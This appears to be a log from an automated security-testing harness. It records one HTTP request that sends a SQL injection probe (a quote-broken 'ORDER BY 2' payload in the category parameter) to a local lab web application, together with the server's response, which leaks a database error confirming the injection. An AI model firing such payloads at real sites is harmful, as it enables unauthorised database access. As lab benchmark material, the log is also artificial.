# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_orderby_2
- **Call ID**: 3IiguTbnJKMsOnpIP7M7J9whrGj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: category=Nature' ORDER BY 2-- -
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32811/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32811/)
[info] request packet (204 bytes):
GET /?category=Nature%27+ORDER+BY+2--+- HTTP/1.1
Host: 127.0.0.1:32811
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32811 is open
[info] dns: 110ns, connect: 322.165µs, server: 6.273711ms, total: 7.141755ms
[info] response: HTTP/1.1 200 OK (body size: 1373)
[info] response packet [size:1572] saved to /home/djx/yakit-projects/temp/http-response-4118838859.txt
[info] response packet (1572 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:57:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '2' in 'order clause'
``````````

## STDERR

(empty)
